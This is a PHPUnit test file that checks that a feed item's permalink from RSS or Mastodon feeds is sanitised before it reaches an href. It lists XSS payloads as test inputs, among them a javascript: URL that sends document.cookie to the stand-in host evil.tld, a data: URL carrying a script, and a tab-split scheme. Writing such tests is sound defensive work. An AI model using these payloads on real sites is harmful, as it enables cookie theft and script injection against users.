<?php declare(strict_types=1);

namespace Tests\SocialNetwork\FeedsApi\Dto;

use App\Criticalmass\SocialNetwork\FeedsApi\Dto\FeedItem;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

/**
 * Sicherheitsbericht F8: Permalinks kommen aus fremden Feeds (RSS-<link>,
 * Mastodon) und landen in einem href.
 */
final class FeedItemPermalinkTest extends TestCase
{
    /** @return array<string, mixed> */
    private function response(mixed $permalink): array
    {
        return [
            'id' => 1,
            'uniqueIdentifier' => 'abc',
            'permalink' => $permalink,
            'title' => 'Titel',
            'text' => 'Text',
            'dateTime' => '2026-12-01T18:00:00+00:00',
            'createdAt' => '2026-12-01T18:05:00+00:00',
            'profile' => ['id' => 7],
        ];
    }

    /** @return iterable<string, array{mixed}> */
    public static function unsafe(): iterable
    {
        yield 'javascript' => ['javascript:fetch("//evil.tld/?"+document.cookie)'];
        yield 'data' => ['data:text/html,<script>alert(1)</script>'];
        yield 'Tab im Schema' => ["java\tscript:alert(1)"];
        yield 'kein String' => [['x']];
    }

    #[DataProvider('unsafe')]
    public function testUnsafePermalinksAreDropped(mixed $permalink): void
    {
        self::assertNull(FeedItem::fromApiResponse($this->response($permalink))->getPermalink());
    }

    public function testHttpPermalinksAreKept(): void
    {
        self::assertSame(
            'https://norden.social/@cm/1',
            FeedItem::fromApiResponse($this->response('https://norden.social/@cm/1'))->getPermalink(),
        );
    }

    public function testMissingPermalinkStaysNull(): void
    {
        $data = $this->response(null);
        unset($data['permalink']);

        self::assertNull(FeedItem::fromApiResponse($data)->getPermalink());
    }
}
